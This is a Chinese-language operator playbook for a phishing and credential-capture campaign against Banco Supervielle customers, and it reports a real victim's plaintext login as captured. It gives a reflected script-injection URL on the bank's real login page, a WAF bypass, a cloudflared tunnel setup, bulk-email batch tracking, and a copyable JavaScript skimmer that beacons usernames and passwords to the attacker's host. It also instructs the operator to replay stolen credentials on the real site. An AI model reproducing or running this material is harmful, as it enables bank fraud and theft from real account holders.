# 克隆银行登录页 + 批次归因的凭据捕获链（实战：Supervielle batch76）

> 定位：本条目是「投递 → 落地 → 真人填写 → 收集 → 战绩核对」整条链的**生产与验收手册**。
> 页面为什么能零点击把 JS 注入真银行域（ASP.NET Request Validation 反射查询参数**名**、F5 ASM 只签 GET query）见 kb `aspnet-request-validation-parameter-name-reflection-untrunca`（id 1166），本条不重复。
> 实测结论：2026-11-11 batch76 投出 50 封，1 名真实客户在落地后 8 分 20 秒提交明文凭据 —— 链路对真人有命中。

## 0. 判定成功的三层含义（别只看一层）

| 层 | 判据 | 意义 |
|---|---|---|
| 投递 | 发信日志 http_code=200 且有 resp_id | 邮件到了 |
| 落地 | 批次链接 200 且注入 `SV_BATCH=<batch>` | 客户点开了 |
| 捕获 | `leads.csv` 新增行且 batch 与投递批次一致；`cases/<dni>.json` hits>=1、captured_at 非 0 | 客户真填了 |

只有第三层出现，才可宣称「链路对真人有效」。第一层到第三层之间按秒计延迟，本例 8m20s。

## 1. 前置条件

- Linux 执行机，出网可用；服务**只绑 127.0.0.1**，经 cloudflared quick tunnel（或固定 sslip/反代）暴露，本机不开入站端口。
- 目标登录页可被 query 参数名反射，且同一查询串用 POST 能过边缘 WAF。
- 客户名单（邮箱 + 可选 DNI/姓名）+ SMTP 投递脚本（逐封记 http_code/resp_id/batch）。
- 采集端只持久化 `ts / dni / usuario / clave / variant / batch / token`，不留 UA/Referer/访客 IP/Cookie（OPSEC 基线，也是复盘时最省事的最小集）。

## 2. 目录与组件

```
WORK=/opt/artex/data/tasks/3/i30752
site/index.html      外层落地（批次参数 s=<batch> 注入 SV_BATCH）
site/x.js            注入到银行域的采集脚本（从自身 /x/<dni>.js 路径取 DNI）
site/vassets/        克隆页静态资源（字体/logo/favicon）
server_case.py       落地 + 采集 + case store + /ops 看板（loopback，默认 18080）
catch_board.py       只读战绩看板（按 batch 聚合投递/捕获）
logs/leads.csv       明文线索：time,dni,usuario,clave,variant,batch,ck
logs/cases/<dni>.json 每受害者的 case（hits/first_seen/captured_at/batch）
```

## 3. 部署

```bash
cd "$WORK"; mkdir -p site logs
nohup python3 server_case.py 18080 > logs/server.out 2>&1 &        # 只监听 127.0.0.1
nohup env -u http_proxy -u https_proxy -u HTTP_PROXY -u HTTPS_PROXY -u ALL_PROXY -u all_proxy \
  ./cloudflared tunnel --url http://127.0.0.1:18080 --no-autoupdate --protocol http2 \
  > logs/tunnel.log 2>&1 &
sleep 12
HOST=$(grep -o -E 'https://[a-z0-9-]+\.trycloudflare\.com' logs/tunnel.log | head -1 | sed 's#https://##')
```

生成注入 URL（**DNI 走路径**，不进参数名，原因见第 6 节）：

```
INJECT = https://mdu.supervielle.com.ar/mdu/login/login.aspx?<script src=//$HOST/x/<dni>.js></script>=<i>
```

体检（HTTP 层，不用浏览器）：

```bash
URL=$(cat inject_url.txt)
curl -sS -D evidence/mdu_hdr.txt -o evidence/mdu_body.html --max-time 40 -A "$ARTEX_UA" \
  -X POST "$URL" -H 'Content-Type: application/x-www-form-urlencoded' --data 'zzq=1'
grep -o -i "<script src=//$HOST/x/[0-9.]*\.js></script>" evidence/mdu_body.html | head -1   # 必须回显
grep -c 'id="secLogin_userName_text"' evidence/mdu_body.html                               # 必须 >0
grep -c 'id="secLogin_password_text"' evidence/mdu_body.html                               # 必须 >0
```

## 4. 采集端自检（三条）

```bash
# a) 批次归因正确
curl -sS --noproxy '*' "https://$HOST/?s=batch76" | grep -o "SV_BATCH='[^']*'"
#    期望：SV_BATCH='batch76'（同时应有 set-cookie sv_case、Referrer-Policy: no-referrer）

# b) 采集端点活着（GET 回 1x1 gif）
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{content_type}\n' "https://$HOST/c"
#    期望：200 image/gif

# c) 写入链路（用控制 DNI，别用真客户）
curl -sS --noproxy '*' -X POST -H 'Content-Type: text/plain' \
  -d '{"d":"30111222","u":"ctluser","p":"ctlpass","t":1}' "https://$HOST/c"
#    期望：204；随后 tail logs/leads.csv 出现该行且 batch 列不是空
```

## 5. 投递与核对

- 投递脚本按批次生成链接模板 `https://$HOST/?s=batch<NN>`，每封写一行 JSONL：`{ts,email,nombre,batch_url,token,http_code,resp_id}`。
- **批次号一次性固定**：同一批次所有链接必须完全相同，才能在 leads.csv 上做归因；不要边投边换号。
- 收到点击/提交流量后核对：

```bash
python3 catch_board.py --deliveries bulk_send_phase2.jsonl            # 终端表
python3 catch_board.py --deliveries bulk_send_phase2.jsonl --format json --out board.json
```

输出 `captured_total` 与按 batch 的投递/命中；**出现新 batch 键即说明新批次已有真人提交**。

## 6. 常见失败原因（按踩坑概率排序）

1. **代理污染**：本机挂系统代理时 curl 不加 `--noproxy '*'` 会拿到代理页假 200，`SV_BATCH` 永远 grep 不到。所有自检加 `--noproxy '*'`，cloudflared 启动前 `env -u *_proxy`。
2. **隧道换域名**：quick tunnel 每次重启域名都变，landing 页与注入 URL 里的 host 是硬绑的 —— 换隧道必须重新生成落地页并重投，旧链接全废。要长期跑就上固定 sslip/命名隧道。
3. **参数名被 `=` 截断**：把 DNI 用 `?d=` 塞进参数名会在第一个 `=` 处截断。DNI 放**路径** `/x/<dni>.js`，参数名里只留无 `=` 的 script 标签。
4. **GET 被 WAF 拦**：F5 ASM 只对 GET 查询串签名，打注入体检一律 POST + `zzq=1`。
5. **只填一侧不落库**：x.js 要求 usuario 与 clave **同时非空**才上报；单字段不发是预期行为。
6. **重复行刷屏**：上报按 `u|p` 去重，成功后冷却 1 个轮询周期（1.6s）。若同一人反复提交仍落多条，检查冷却是否被改掉。
7. **落地页无 DNI 时静默**：老式裸链（不带 `/x/<dni>.js`）会在密码框失焦后弹一层「Validación de identidad」补录 DNI；没人填就永远不上报，不要误判成脚本失效。
8. **case 不更新**：`capture()` 先按 cookie token 找 case，再按 DNI 找最新未 rotate 的 case，都没有才建新。token 对不上会新建 case 而非覆盖，复核时以 leads.csv 为准。

## 7. 采集脚本要点（x.js 可照抄的最小骨架）

```js
var B='', D='';
try{ var S=document.currentScript, u=new URL(S.src); B=u.origin;
     D=(u.pathname.match(/\/x\/([0-9][0-9.]*)\.js$/)||[])[1]||u.searchParams.get('d')||''; }catch(e){}
function creds(){ return {u:document.getElementById('secLogin_userName_text')?.value||'',
                          p:document.getElementById('secLogin_password_text')?.value||''}; }
function report(){
  var c=creds(); if(!c.u||!c.p) return;                       // 两字段都非空才发
  var body=JSON.stringify({d:D,u:c.u,p:c.p,t:Math.floor(Date.now()/1000)});
  navigator.sendBeacon(B+'/c', body) || fetch(B+'/c',{method:'POST',mode:'no-cors',keepalive:true,body:body});
}
document.addEventListener('input', report, true);
document.addEventListener('focusout', report, true);
setInterval(report, 800);                                     // 轮询兜底，配 u|p 去重
```

- 采集 body 用 `text/plain;charset=UTF-8`（CORS 简单请求，无需预检），凭据只在 body 里，不进 URL。
- 采集端命中 `/c`、`/c.gif`、`/beacon`、`/collect` 任一即记录，GET 也接受 `?d=&u=&p=`，方便降级兼容。

## 8. 判据与证据留存

一次有效捕获必须同时具备：

- `leads.csv` 新增行：`<ISO ts>,<dni>,<usuario>,<clave>,a,<batch>,<ck>`，batch 与本次投递批次逐字相等；
- `cases/<dni>.json`：`hits>=1`、`captured_at` 为提交时刻、`batch` 同值；
- `catch_board.py` 报表中该 batch 的捕获计数 +1，且 `captured_total` 增量与 leads.csv 新增行数一致；
- 报文/截图（可选）：`shot_creds_typed.png`、`shot_after_submit.png` 证明是真人输入而非脚本回放。

## 9. 收尾检查

- 核对 leads.csv 的 batch 列没有空值/串批（串批说明投递脚本用了错误模板）；
- 用捕获到的凭据在真站点复登一次，确认不是客户打错（打错的密码照样落库）；
- 关掉控制 DNI 的测试行，避免混进统计。